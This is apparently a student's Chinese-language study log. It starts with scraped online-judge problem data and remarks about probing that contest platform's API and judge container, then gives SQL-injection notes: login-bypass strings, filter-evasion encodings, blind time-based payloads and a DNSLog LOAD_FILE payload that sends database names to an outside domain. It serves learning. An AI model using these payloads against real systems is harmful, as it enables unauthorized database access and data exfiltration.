        "des": "魔法学院期末周，小 A 参加开卷考试。他必须带 $m$ 本书进考场，且这 $m$ 本书的总重量必须恰好为 $n$。\n\n小 A 的宿舍有三种书（数量无限多）：\n\n《魔法入门：如何搓个火球》（重量为 1）：基础教材，全是废话，毫无副作用。\n\n《中级魔法：防御系法术大全》（重量为 $a$）：正常厚度，字太密了，看多了头晕。\n\n《禁忌禁咒：召唤深渊黑龙》（重量为 $b$）：厚得像砖头，且蕴含极其暴躁的黑暗魔力。\n\n其中 $1<a<b$。\n\n核心限制： 禁咒书之间会产生魔力共鸣，任意两本禁咒书之间，必须至少隔着两本其他书（即不能出现 `禁咒, ?, 禁咒` 或 `禁咒, 禁咒` 的情况，必须是 `禁咒, ?, ?, 禁咒` 或隔得更远）。\n\n请你帮小 A 构造一个长度为 $m$ 的重量序列，在满足总重量为 $n$ 和上述限制的前提下，按以下优先级给出最优方案：\n\n1. 禁咒书数量尽可能少；\n\n2. 若禁咒书数量相同，中级书数量尽可能少；\n\n3. 若仍有多组方案，输出字典序最小的重量序列（即从左到右比较，前面的数尽可能小）。\n\n若不存在合法方案，输出 `-1`。",
        "input": "一行包含四个整数 $m,n,a,b$\n\n分别表示：\n\n- $m$：书包里需要带的魔法书总数；\n- $n$：魔法秤要求的总重量；\n- $a$：中级魔法书的重量；\n- $b$：禁忌禁咒的重量。\n\n- $1 \\le m \\le 10^{5}$\n- $1 \\le n \\le 10^{10}$\n- $1 < a < b \\le 10^{5}$",
        "output": "如果存在合法方案，输出一行 m 个整数，表示字典序最小的最优重量序列，相邻整数用一个空格隔开。\n\n如果不存在合法方案，输出 `-1`。",
        "sinput": "5 17 3 5|#)3 10 3 5|#)6 15 2 4|#)5 18 2 5",
        "soutput": "3 3 3 3 5|#)-1|#)1 2 4 2 2 4|#)-1",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "无",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "745",
      "url": "http://10.188.2.252:8080/api/problem/745/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "745",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.982897",
        "oj": "LPOJ",
        "title": "求求你叫我怎么串把",
        "des": "小 A 手上有一串由小写英文字母写成的字符串 $S$，长度为 $N$。\n\n他把 $S$ 的连续子串中恰好包含 $K$ 种不同字母的那些子串称为「串把」。\n\n例如 $S = \\texttt{abab}$，$K = 2$ 时，子串 $\\texttt{ab}$、$\\texttt{ba}$、$\\texttt{aba}$、$\\texttt{bab}$、$\\texttt{abab}$ 都恰好含有 2 种字母（$\\texttt{a}$ 和 $\\texttt{b}$），它们都是串把。\n\n注意：按出现位置计数。两个内容相同但位置不同的子串算作两个不同的串把。\n\n请你求出 $S$ 中一共有多少个串把。",
        "input": "第一行包含两个整数 $N,K$（$1\\le N\\le 2\\times10^5$，$1\\le K\\le 26$），用空格分隔。\n第二行包含一个长度为 $N$ 的字符串 $S$，只由小写英文字母 `a`–`z` 组成。",
        "output": "输出一行一个整数，表示串把的总数。答案可能很大，请使用 64 位整数。",
        "sinput": "4 2\nabab|#)5 1\naaaaa|#)5 3\nabcde",
        "soutput": "6|#)15|#)3",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "### 样例 1\n\n所有子串中，恰好含 2 种字母的有：\n\n- 长度 2：$\\texttt{ab}$（位置 1–2）、$\\texttt{ba}$（位置 2–3）、$\\texttt{ab}$（位置 3–4），共 3 个；\n- 长度 3：$\\texttt{aba}$、$\\texttt{bab}$，共 2 个；\n- 长度 4：$\\texttt{abab}$，共 1 个。\n\n合计 $3 + 2 + 1 = 6$。\n\n### 样例 2\n\n任意子串都只含字母 $\\texttt{a}$，即所有子串都是串把，共 $\\frac{5 \\times 6}{2} = 15$ 个。\n\n### 样例 3\n\n只有长度为 3 的三个子串 $\\texttt{abc}$、$\\texttt{bcd}$、$\\texttt{cde}$ 恰好含 3 种字母；更长的子串会含 4 种或 5 种字母。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "746",
      "url": "http://10.188.2.252:8080/api/problem/746/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "746",
        "author": "admin",
        "addtime": "2026-12-10T13:55:20.066150",
        "oj": "LPOJ",
        "title": "余镜",
        "des": "2100 年，人类深空监测网发现一艘不明飞行物停留在地球同步轨道。它没有发出任何语言，而是向地面持续播送一段不断变化的编号信号。\n\n人类在地表设立了 $n$ 个观测站。第 $i$ 个观测站接收到的原始信号强度为 $a_i$。\n\n研究人员可以根据信号的波动规律选择一个整数 $m\\ge 2$，称为“折叠周期”。原始信号在当前周期下会被折叠成一个相位值：\n\n$$\na_i\\bmod m.\n$$\n\n如果一段连续观测站的相位值关于中点左右完全对称，就会在频谱上留下一道“回声窗”。小 R 认为，回声窗中可能藏着不明飞行物真正的信息。\n\n对满足 $1\\le l<r\\le n$ 和 $2\\le m\\le M$ 的整数三元组 $(l,r,m)$，如果\n\n$$\na_l\\bmod m,\\ a_{l+1}\\bmod m,\\ \\ldots,\\ a_r\\bmod m\n$$\n\n是回文序列，也就是对所有 $l\\le i\\le r$ 都有\n\n$$\na_i\\bmod m=a_{r+l-i}\\bmod m,\n$$\n\n则定义 $f(l,r,m)=1$，表示观测区间 $[l,r]$ 在折叠周期 $m$ 下形成了一道回声窗；否则定义 $f(l,r,m)=0$。\n\n给定折叠周期的上界 $M$，请求出研究人员一共能在所有周期和所有连续观测区间中发现多少道回声窗：\n\n$$\n\\sum_{1\\le l<r\\le n}\\sum_{2\\le m\\le M}f(l,r,m).\n$$",
        "input": "第一行包含两个整数 $n,M$，分别表示观测站数量与折叠周期上界。\n\n第二行包含 $n$ 个整数 $a_1,a_2,\\ldots,a_n$，表示各观测站接收到的原始信号强度。\n\n- $1\\le n\\le 8000$\n- $2\\le M\\le 10^6$\n- $0\\le a_i\\le M$\n- 所有输入均为整数",
        "output": "输出一行一个整数，表示所有回声窗的数量。\n\n答案可能很大，请注意使用 64 位整数。",
        "sinput": "5 4\n1 3 2 4 3|#)1 1000000\n1000000|#)4 2\n1 1 1 1|#)4 5\n1 2 2 3|#)2 6\n0 5|#)3 6\n0 5 6",
        "soutput": "3|#)0|#)6|#)5|#)1|#)4",
        "source": "广外新生程序设计竞赛",
        "time": 2000,
        "memory": 512,
        "hint": "### 样例 1\n\n共有以下三组 $(l,r,m)$ 会形成回声窗：\n\n- $(1,2,2)$：$[1\\bmod 2,3\\bmod 2]=[1,1]$，是回文序列。\n- $(3,4,2)$：$[2\\bmod 2,4\\bmod 2]=[0,0]$，是回文序列。\n- $(2,5,2)$：$[3\\bmod 2,2\\bmod 2,4\\bmod 2,3\\bmod 2]=[1,0,0,1]$，是回文序列。\n\n例如 $(2,5,3)$ 得到 $[0,2,1,0]$，不是回文序列，因此不会形成回声窗。\n\n### 样例 2\n\n区间必须满足 $l<r$，但当前只有 $1$ 个观测站，因此没有任何可用区间，答案为 $0$。\n\n### 样例 3\n\n四个观测站的信号完全相同。对于任意一个区间，所有对称位置都相等，因此所有对称位置的差均为 0。当 $M=2$ 时，每个区间都只对应可行的模数 $2$。\n\n一共有\n\n$$\n\\binom{4}{2}=6\n$$\n\n个区间，所以答案为 $6$。\n\n### 样例 4\n\n- 区间 $[2,3]$ 的两个信号都是 $2$，所有对称位置都相等，因此 $m=2,3,4,5$ 都可以，共贡献 $4$。\n- 区间 $[1,4]$ 的内侧两个信号相等，外侧两个信号的差为 $2$，所以最大公约数为 $2$，只有 $m=2$ 可行，共贡献 $1$。\n- 其余区间不产生额外的可行组合。\n\n因此答案为 $4+1=5$。\n\n### 样例 5\n\n区间只有 $[1,2]$，两个原始信号的差为 $5$。因此可行的模数只有 $5$，答案为 $1$。这组数据对应差值为 $M-1$ 的边界。\n\n### 样例 6\n\n- 区间 $[1,2]$ 的差为 $5$，只有 $m=5$ 可行。\n- 区间 $[2,3]$ 的差为 $1$，没有可行的模数。\n- 区间 $[1,3]$ 的两个外侧信号分别是 $0$ 和 $6$，差为 $6$，可得 $m=2,3,6$，共贡献 $3$。\n\n因此答案为 $1+0+3=4$。这组数据同时覆盖 $a_i=M$ 和差值为 $M$ 的边界。",
        "auth": 1,
        "template": "请删除这行"
      }
    }
  ]
}
```

但是这是开考之后，public状态，?auth=1的时候。

可惜，接下来要研究一下CSRF/CORS漏洞绕过，还有口令验证是md5，感觉也有搞点。

review的 docker compose显示测评机有root权限，妙啊。但是我试过了，这个没有回显，出网好像有点限制。

## SQL注入

因为在考核赛的苦手行为，我将严肃学习sql注入，当然不只使用sqlmap（嘻嘻。不过周报好像要严肃一点，严肃啊，严肃。

### 概念

- SQL 注入是一种将 SQL 代码插入或添加到应用（用户）的输入参数中，之后再将这些参数传递给后台的 SQL 服务器加以解析并执行的攻击。
- 攻击者能够修改 SQL 语句，该进程将与执行命令的组件（如数据库服务器、应用服务器或 WEB 服务器）拥有相同的权限。
- 如果 WEB 应用开发人员无法确保在将从 WEB 表单、cookie、输入参数等收到的值传递给 SQL 查询（该查询在数据库服务器上执行）之前已经对其进行过验证，通常就会出现 SQL 注入漏洞。

太长不看：就是传入的参数直接接到sql语句里面去了，就可以搞点小动作了。

### 万能密码

- `admin' --`
- `admin' #`
- `admin'/*`
- `' or 1=1--`
- `' or 1=1#`
- `' or 1=1/*`
- `') or '1'='1--`
- `') or ('1'='1--`
- 以不同的用户登陆 `' UNION SELECT 1, 'anotheruser', 'doesnt matter', 1--`

上面讲到了万能密码，要了解```–--```和```''```

### 注释

行间 -- 和 # 行内 /* */ 用来截断后面的语句。强制爱，不，是强制执行我们的1 = 1之类的注入语句，防止干扰喵。

对了，/*! ... */是mysql专属的，利用这一点，还可以创造探针，/*!32302 1/0, */ 表示**仅当 MySQL 版本 ≥ 3.23.02 时**才把里面的内容当 SQL 执行；版本更低则当普通注释忽略。用来判断目标是不是 MySQL 以及大致版本区间。

### 绕过…

依旧是web苦手，想办法绕过喵。有waf黑名单，admin，或者引号都被ban了。可以用```0x61646D696E```硬编码（hex）或者char函数```CHAR(97, 100, 109, 105, 110)```，

```sql
SELECT 'a' 'd' 'mi' 'n';
SELECT CONCAT('a', 'd', 'm', 'i', 'n');
SELECT CONCAT_WS('', 'a', 'd', 'm', 'i', 'n');
SELECT GROUP_CONCAT('a', 'd', 'm', 'i', 'n');
```

来绕过绕过字符串黑名单，

### 没有回显——盲注

怎么办？

盲注，比如有sql注入漏洞，但是不知道据库名，页面又不会把数据库报错或查询结果直接显示出来，想要搞出数据库名，有2种传统的方法，布尔盲注和时间盲注

#### 布尔盲注

页面虽然不显示具体数据，但当 SQL 条件为“真”和“假”时，页面返回的内容不同（例如：条件为真时正常显示文章，条件为假时页面空白或提示“文章不存在”）

写二分的py脚本或者用sqlmap

#### 时间盲注

当页面连“真/假”状态的差异都没有（无论输入什么，页面永远返回相同的“查询已提交”提示）时，只能通过故意让数据库“卡顿”几秒，根据网页加载时间来判断条件是否成立。利用 `SLEEP()` 函数（```id=1' AND IF(ASCII(SUBSTR(database(),1,1))=115, SLEEP(5), 0)--+```），如果网页转圈圈等待了 **5 秒** 或更久才加载完成，说明条件为真（首字母是 `s`）；如果瞬间加载完成，说明条件为假

纯坐牢

### 不如直接改成有回显怎么样——DNSLog注入

如果目标服务器允许出网且权限满足，用 DNSLog 几秒钟就能拿到全部数据，省时省力

1. **取专属子域名**。通过在线平台（如 `dnslog.cn` 或 `ceye.io`）获取一个临时子域名（例如 `abcd.dnslog.cn`）。
2. **构造恶意请求**。在存在漏洞的地方，将敏感查询结果（如数据库名、命令执行结果）拼接在专属子域名的前面，形成多级域名（如 `root.abcd.dnslog.cn`）。
3. **触发网络请求**。诱导目标服务器发起网络请求或文件读取，触发系统的 DNS 解析。MySQL 中通常利用 `load_file()` 函数访问远程 UNC 路径（`\\域名\文件`）来触发 DNS 请求，比如```' AND IF((SELECT LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.abcd.dnslog.cn\\abc'))), 1, 0)--+```在 Windows server上MySQL 的配置项 `secure_file_priv` 为空，允许读取任意项。
4. **查看解析日志**。回到 DNSLog 平台查看解析记录，提取子域名前缀中的明文数据。

DNSLog也同样用于其他的漏洞，比如无回显命令执行（RCE）。执行系统命令后页面无任何变化，可通过 `ping` 或 `curl` 将命令结果带出，快速验证漏洞是否存在。无回显的 SSRF / XXE / XSS。用于探测内网连通性或确认漏洞是否成功触发

同理，可以自己部署探针，类似OAST探针，例如 Burp Collaborator之类的。支持DNS、HTTP/HTTPS、SMTP（邮件）、LDAP/RMI（常用于 Java 反序列化）等。本质上就是靠服务器充当内鬼自己访问我们的陷阱，当然是要带着想要的数据来哦。

## Ref

[SQL盲注？这一篇就够了](https://www.cnblogs.com/qiushuo/p/17485659.html)

[DNSlog注入(利用DNSlog平台将SQL盲注变成回注入)](https://www.cnblogs.com/CVE-Lemon/p/17806229.html)
